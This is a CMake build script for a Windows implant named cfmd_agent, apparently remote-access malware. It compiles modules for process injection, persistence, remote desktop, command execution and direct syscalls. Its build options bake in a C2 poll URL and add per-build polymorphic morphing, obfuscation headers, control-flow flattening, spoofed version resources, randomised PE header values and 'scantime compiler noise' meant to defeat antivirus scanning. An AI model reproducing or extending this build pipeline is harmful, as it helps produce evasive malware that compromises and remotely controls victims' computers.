cmake_minimum_required(VERSION 3.16)
project(cfmd_agent LANGUAGES CXX)

set(CMAKE_CXX_STANDARD 17)
set(CMAKE_CXX_STANDARD_REQUIRED ON)

if(NOT WIN32)
    message(FATAL_ERROR "cfmd_agent is a Windows PE. On Linux use MinGW-w64 (CMAKE_SYSTEM_NAME=Windows).")
endif()

option(AGENT_USE_MASM "Build bootstrap.asm with ml64 (MSVC toolchain)" OFF)

set(AGENT_SOURCES
    src/main.cpp
    src/util.cpp
    src/http.cpp
    src/exec.cpp
    src/inject.cpp
    src/fs.cpp
    src/rd.cpp
    src/sync.cpp
    src/smap.cpp
    src/persist.cpp
    src/morph_junk.cpp
    src/sys.cpp
)

set(AGENT_GEN_DIR "" CACHE PATH "Writable per-pool generated sources (config.h, morph_junk.inc, dfa.inc, obf.h)")
set(AGENT_OBF_HEADER "" CACHE FILEPATH "Force-included per-build string/code obfuscation header")
set(AGENT_MORPH_CODE "" CACHE FILEPATH "Generated CFF source")
set(AGENT_FAMILY_SRC "" CACHE FILEPATH "Generated family IAT / extra section")
set(AGENT_FAMILY_RC "" CACHE FILEPATH "Generated VERSIONINFO resource")
set(AGENT_IMAGE_BASE "" CACHE STRING "Per-build preferred ImageBase")
set(AGENT_SUBSYSTEM "" CACHE STRING "Per-build linker subsystem (windows:6.1)")
set(AGENT_IMAGE_VER_MAJOR "0" CACHE STRING "PE MajorImageVersion")
set(AGENT_IMAGE_VER_MINOR "0" CACHE STRING "PE MinorImageVersion")
set(AGENT_STACK_RESERVE "" CACHE STRING "PE SizeOfStackReserve")
set(AGENT_HEAP_RESERVE "" CACHE STRING "PE SizeOfHeapReserve")
set(AGENT_EXTRA_CXX_FLAGS "" CACHE STRING "Per-build scantime compiler noise")

if(AGENT_USE_MASM)
    enable_language(ASM_MASM)
    list(APPEND AGENT_SOURCES asm/bootstrap.asm)
else()
    enable_language(ASM)
    list(APPEND AGENT_SOURCES asm/bootstrap.S)
endif()
enable_language(ASM)
list(APPEND AGENT_SOURCES asm/syscall_x64.S)
if(AGENT_FAMILY_RC)
    enable_language(RC)
endif()

add_executable(cfmd_agent WIN32 ${AGENT_SOURCES})
if(AGENT_MORPH_CODE)
    target_sources(cfmd_agent PRIVATE ${AGENT_MORPH_CODE})
endif()
if(AGENT_FAMILY_SRC)
    target_sources(cfmd_agent PRIVATE ${AGENT_FAMILY_SRC})
endif()
if(AGENT_FAMILY_RC)
    target_sources(cfmd_agent PRIVATE ${AGENT_FAMILY_RC})
endif()
if(AGENT_GEN_DIR)
    target_include_directories(cfmd_agent PRIVATE ${AGENT_GEN_DIR})
endif()
target_include_directories(cfmd_agent PRIVATE include ${CMAKE_CURRENT_SOURCE_DIR})
if(AGENT_EXTRA_CXX_FLAGS)
    separate_arguments(_agent_extra_cxx NATIVE_COMMAND "${AGENT_EXTRA_CXX_FLAGS}")
    target_compile_options(cfmd_agent PRIVATE $<$<COMPILE_LANGUAGE:CXX>:${_agent_extra_cxx}>)
endif()

set(AGENT_SYNC_URL "" CACHE STRING "C2 poll URL baked into the exe")
if(NOT AGENT_SYNC_URL STREQUAL "")
    target_compile_definitions(cfmd_agent PRIVATE "AGENT_SYNC_URL=\"${AGENT_SYNC_URL}\"")
endif()

set(AGENT_BUILD_TAG "" CACHE STRING "Build tag reported by the agent")
if(NOT AGENT_BUILD_TAG STREQUAL "")
    target_compile_definitions(cfmd_agent PRIVATE "AGENT_BUILD_TAG=\"${AGENT_BUILD_TAG}\"")
endif()

set(AGENT_MORPH_SEED "" CACHE STRING "Per-build morph seed")
if(NOT AGENT_MORPH_SEED STREQUAL "")
    target_compile_definitions(cfmd_agent PRIVATE "AGENT_MORPH_SEED=\"${AGENT_MORPH_SEED}\"")
endif()

option(AGENT_CUSTOM_ENTRY "Polymorphic CRT entry wrapper (agent_morph_entry)" OFF)
option(AGENT_TLS_CB "Keep TLS callback symbols from being GC'd" OFF)

if(MINGW OR CMAKE_CXX_COMPILER_ID STREQUAL "GNU")
    target_link_libraries(cfmd_agent PRIVATE winhttp gdiplus ole32 oleaut32 gdi32 user32 d3d11 dxgi version bcrypt winmm iphlpapi advapi32 shell32 uuid psapi taskschd)
    target_compile_options(cfmd_agent PRIVATE
        -Os -ffunction-sections -fdata-sections
        -fno-rtti -fno-exceptions -fno-threadsafe-statics -fno-ident
    )
    target_link_options(cfmd_agent PRIVATE
        -static -static-libgcc -static-libstdc++
        -mwindows -s -Wl,--gc-sections
    )
    if(AGENT_CUSTOM_ENTRY)
        target_link_options(cfmd_agent PRIVATE -Wl,-e,agent_morph_entry -Wl,--undefined,agent_morph_entry)
    endif()
    if(AGENT_TLS_CB)
        target_link_options(cfmd_agent PRIVATE -Wl,--undefined,agent_tls_cb0)
    endif()
    if(AGENT_IMAGE_BASE)
        target_link_options(cfmd_agent PRIVATE "-Wl,--image-base,${AGENT_IMAGE_BASE}")
    endif()
    if(AGENT_SUBSYSTEM)
        target_link_options(cfmd_agent PRIVATE "-Wl,--subsystem,${AGENT_SUBSYSTEM}")
    endif()
    if(AGENT_STACK_RESERVE)
        target_link_options(cfmd_agent PRIVATE "-Wl,--stack,${AGENT_STACK_RESERVE}")
    endif()
    if(AGENT_HEAP_RESERVE)
        target_link_options(cfmd_agent PRIVATE "-Wl,--heap,${AGENT_HEAP_RESERVE}")
    endif()
    target_link_options(cfmd_agent PRIVATE
        "-Wl,--major-image-version,${AGENT_IMAGE_VER_MAJOR}"
        "-Wl,--minor-image-version,${AGENT_IMAGE_VER_MINOR}"
    )
else()
    target_link_libraries(cfmd_agent PRIVATE winhttp gdiplus ole32 oleaut32 gdi32 user32 d3d11 dxgi version bcrypt winmm iphlpapi advapi32 shell32 uuid psapi taskschd)
    target_compile_options(cfmd_agent PRIVATE /O1 /GL /GR- /EHs-c-)
    target_link_options(cfmd_agent PRIVATE /SUBSYSTEM:WINDOWS /LTCG)
    if(AGENT_CUSTOM_ENTRY)
        target_link_options(cfmd_agent PRIVATE /ENTRY:agent_morph_entry)
    endif()
    if(AGENT_IMAGE_BASE)
        target_link_options(cfmd_agent PRIVATE "/BASE:${AGENT_IMAGE_BASE}")
    endif()
endif()

set_target_properties(cfmd_agent PROPERTIES OUTPUT_NAME "cfmd_agent")
